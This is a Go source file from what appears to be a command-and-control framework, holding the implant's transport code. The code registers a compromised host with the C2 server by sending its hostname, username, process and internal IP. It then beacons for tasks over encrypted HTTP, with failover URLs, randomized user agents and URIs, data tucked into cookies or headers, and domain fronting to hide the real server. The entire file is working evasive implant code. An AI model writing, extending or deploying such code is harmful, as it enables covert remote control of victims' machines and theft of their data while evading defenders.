package implant

import (
	"bytes"
	"crypto/rand"
	"crypto/rsa"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"io"
	"net/http"
	"strings"
	"time"

	"github.com/phantom-c2/phantom/internal/crypto"
	"github.com/phantom-c2/phantom/internal/protocol"
)

// Transport handles HTTP(S) communication with the C2 server.
type Transport struct {
	serverURLs    []string
	currentURLIdx int
	client        *http.Client
	sessionKey    []byte
	serverPub     *rsa.PublicKey
	agentID       string
	agentName     string
	userAgent     string
	registerURIs  []string
	checkInURIs   []string
	dataTransform string
	paramName     string
}

func splitURIList(raw, fallback string) []string {
	var out []string
	for _, p := range strings.Split(raw, ",") {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	if len(out) == 0 {
		out = []string{fallback}
	}
	return out
}

func pickURI(list []string, fallback string) string {
	if len(list) == 0 {
		return fallback
	}
	if len(list) == 1 {
		return list[0]
	}
	var b [2]byte
	if _, err := rand.Read(b[:]); err != nil {
		return list[0]
	}
	return list[int(binary.BigEndian.Uint16(b[:]))%len(list)]
}

// NewTransport creates a new HTTP transport supporting multiple C2 URLs for failover.
// Uses StealthHTTPClient for JA3 randomization, proxy-awareness, and optional domain fronting.
func NewTransport(serverURLs []string, serverPub *rsa.PublicKey) *Transport {
	return &Transport{
		serverURLs:    serverURLs,
		currentURLIdx: 0,
		serverPub:     serverPub,
		userAgent:     RandomUserAgent(),
		client:        StealthHTTPClient(),
		registerURIs:  splitURIList(RegisterURIs, "/api/v1/auth"),
		checkInURIs:   splitURIList(CheckInURIs, "/api/v1/status"),
		dataTransform: strings.ToLower(strings.TrimSpace(DataTransform)),
		paramName:     strings.TrimSpace(ParamName),
	}
}

// currentURL returns the active C2 URL.
func (t *Transport) currentURL() string {
	if len(t.serverURLs) == 0 {
		return ""
	}
	return t.serverURLs[t.currentURLIdx]
}

// nextURL rotates to the next C2 URL in the list (wraps around).
func (t *Transport) nextURL() {
	if len(t.serverURLs) > 0 {
		t.currentURLIdx = (t.currentURLIdx + 1) % len(t.serverURLs)
	}
}

// Register performs the initial key exchange and registration with the server.
func (t *Transport) Register(sysinfo SysInfo) error {
	// Generate session key
	sessionKey, err := crypto.GenerateAESKey()
	if err != nil {
		return err
	}

	// Build registration request
	regReq := protocol.RegisterRequest{
		Hostname:    sysinfo.Hostname,
		Username:    sysinfo.Username,
		OS:          sysinfo.OS,
		Arch:        sysinfo.Arch,
		PID:         sysinfo.PID,
		ProcessName: sysinfo.ProcessName,
		InternalIP:  sysinfo.InternalIP,
		ImplantID:   ImplantID(),
	}

	payload, err := protocol.Marshal(regReq)
	if err != nil {
		return err
	}

	// RSA encrypt session key + payload
	encrypted, err := crypto.PackKeyExchange(t.serverPub, sessionKey, payload)
	if err != nil {
		return err
	}

	// Wrap in registration envelope
	env := &protocol.Envelope{
		Version: protocol.ProtocolVersion,
		Type:    protocol.MsgRegisterRequest,
		Payload: encrypted,
	}

	// Send HTTP request (register URI rotated from the active profile)
	respBody, err := t.sendEnvelope(pickURI(t.registerURIs, "/api/v1/auth"), env)
	if err != nil {
		t.nextURL() // rotate to next C2 URL for next attempt
		return err
	}

	// Parse response
	respEnv, err := protocol.UnwrapFromHTTP(respBody)
	if err != nil {
		return err
	}

	// Decrypt with our session key
	respPayload, err := protocol.OpenEnvelope(respEnv, sessionKey)
	if err != nil {
		return err
	}

	var regResp protocol.RegisterResponse
	if err := protocol.Unmarshal(respPayload, &regResp); err != nil {
		return err
	}

	// Store session state
	t.sessionKey = sessionKey
	t.agentID = regResp.AgentID
	t.agentName = regResp.Name

	return nil
}

// CheckIn sends a check-in with optional task results and receives new tasks.
func (t *Transport) CheckIn(results []protocol.TaskResult) ([]protocol.Task, error) {
	// Build check-in request
	checkIn := protocol.CheckInRequest{
		AgentID: t.agentID,
		Results: results,
	}

	payload, err := protocol.Marshal(checkIn)
	if err != nil {
		return nil, err
	}

	// Encrypt with session key
	env, err := protocol.SealEnvelope(protocol.MsgCheckIn, t.sessionKey, payload)
	if err != nil {
		return nil, err
	}

	// Send (check-in URI rotated from the active profile)
	respBody, err := t.sendEnvelope(pickURI(t.checkInURIs, "/api/v1/status"), env)
	if err != nil {
		t.nextURL() // rotate to next C2 URL for next attempt
		return nil, err
	}

	// Parse response
	respEnv, err := protocol.UnwrapFromHTTP(respBody)
	if err != nil {
		return nil, err
	}

	// Decrypt
	respPayload, err := protocol.OpenEnvelope(respEnv, t.sessionKey)
	if err != nil {
		return nil, err
	}

	var checkInResp protocol.CheckInResponse
	if err := protocol.Unmarshal(respPayload, &checkInResp); err != nil {
		return nil, err
	}

	return checkInResp.Tasks, nil
}

// sendEnvelope wraps an envelope in HTTP JSON and POSTs it, honoring the
// profile's client data transform (body, cookie, header or query param).
func (t *Transport) sendEnvelope(path string, env *protocol.Envelope) ([]byte, error) {
	httpBody, err := protocol.WrapForHTTP(env, time.Now().Unix())
	if err != nil {
		return nil, err
	}

	var body io.Reader = bytes.NewReader(httpBody)
	param := t.paramName
	if param == "" {
		param = "sess"
	}
	cookieVal := ""
	headerVal := ""
	switch t.dataTransform {
	case "cookie", "header", "uri":
		enc := base64.RawURLEncoding.EncodeToString(httpBody)
		switch t.dataTransform {
		case "cookie":
			cookieVal = param + "=" + enc
			body = nil
		case "header":
			headerVal = enc
			body = nil
		case "uri":
			if strings.Contains(path, "?") {
				path += "&"
			} else {
				path += "?"
			}
			path += param + "=" + enc
			body = nil
		}
	}

	url := t.currentURL() + path
	req, err := http.NewRequest("POST", url, body)
	if err != nil {
		return nil, err
	}

	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", t.userAgent)
	if cookieVal != "" {
		req.Header.Set("Cookie", cookieVal)
	}
	if headerVal != "" {
		req.Header.Set(param, headerVal)
	}

	// Domain fronting: override the HTTP Host header so the CDN routes the
	// request to the real C2 origin while the TLS SNI points at the CDN host.
	if HostHeader != "" {
		req.Host = HostHeader
	}

	resp, err := t.client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	return io.ReadAll(io.LimitReader(resp.Body, 10<<20)) // 10MB limit
}

// GetAgentID returns the assigned agent ID.
func (t *Transport) GetAgentID() string {
	return t.agentID
}

// GetAgentName returns the assigned agent name.
func (t *Transport) GetAgentName() string {
	return t.agentName
}

// wrapRegistrationForHTTP creates a JSON wrapper for the registration envelope.
func wrapRegistrationForHTTP(env *protocol.Envelope) ([]byte, error) {
	raw := protocol.EnvelopeToBytes(env)
	wrapper := protocol.HTTPWrapper{
		Data:      crypto.Base64Encode(raw),
		Timestamp: time.Now().Unix(),
	}
	return json.Marshal(wrapper)
}
